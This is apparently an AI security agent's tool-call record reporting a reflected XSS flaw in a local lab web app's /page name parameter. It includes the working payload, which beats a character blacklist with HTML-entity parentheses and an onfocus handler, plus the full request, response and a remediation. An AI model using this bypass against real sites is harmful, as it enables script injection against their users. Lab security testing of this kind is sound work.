# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"上报已确认的 /page 反射型 XSS 风险","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"响应正文片段: \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"\" autofocus onfocus=alert\u0026#40;'XSS'\u0026#41; x=\"\"\u003e，属性实体解码后即 onfocus=alert('XSS')；黑名单仅 [\u003c,\u003e,(,),throw,`,´,javascript]，未覆盖 HTML 实体与 onfocus 事件；check.js 会主动对 [autofocus]/[onfocus] 元素派发 focus 事件。","parameter":"name","payload":"\" autofocus onfocus=alert\u0026#40;'XSS'\u0026#41; x=\"","reproduction":"1) GET http://127.0.0.1:32957/page?name=%22+autofocus+onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B+x%3D%22; 2) 服务端未拦截并将 payload 原样拼入 \u003cimg src=\"...\"\u003e，返回页面中出现 onfocus=alert\u0026#40;'XSS'\u0026#41;；3) 浏览器解析属性实体后等同于 onfocus=alert('XSS')，元素获得焦点即执行。本环境容器内 PhantomJS 因 Qt offscreen 插件缺失崩溃，因此改用浏览器侧语义确认载荷可执行。","request":"GET /page?name=%22+autofocus+onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B+x%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:32957\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n","response":"HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\n\r\n...\u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e\u003cimg src=\"\" autofocus onfocus=alert\u0026#40;'XSS'\u0026#41; x=\"\"\u003e...","severity":"high","solution":"对 name 参数做上下文相关的 HTML 属性编码（引号、尖括号、事件属性一律转义），并改用白名单校验；不要依赖字符黑名单，也不要将用户输入直接拼进 \u003cimg src\u003e 属性。","summary":"/page 的 name 参数未做 HTML 属性上下文编码，被直接拼入 \u003cimg src=\"...\"\u003e。黑名单漏掉 HTML 实体与事件属性，使用 \" autofocus onfocus=alert\u0026#40;'XSS'\u0026#41; x=\" 即可在客户端执行 alert('XSS')，构成反射型 XSS。","target":"http://127.0.0.1:32957/page","title":"反射型 XSS（Dalgona Star /page name 参数）/ Reflected XSS via name parameter","type":"xss"},"identifier":"report_reflected_xss"}
```

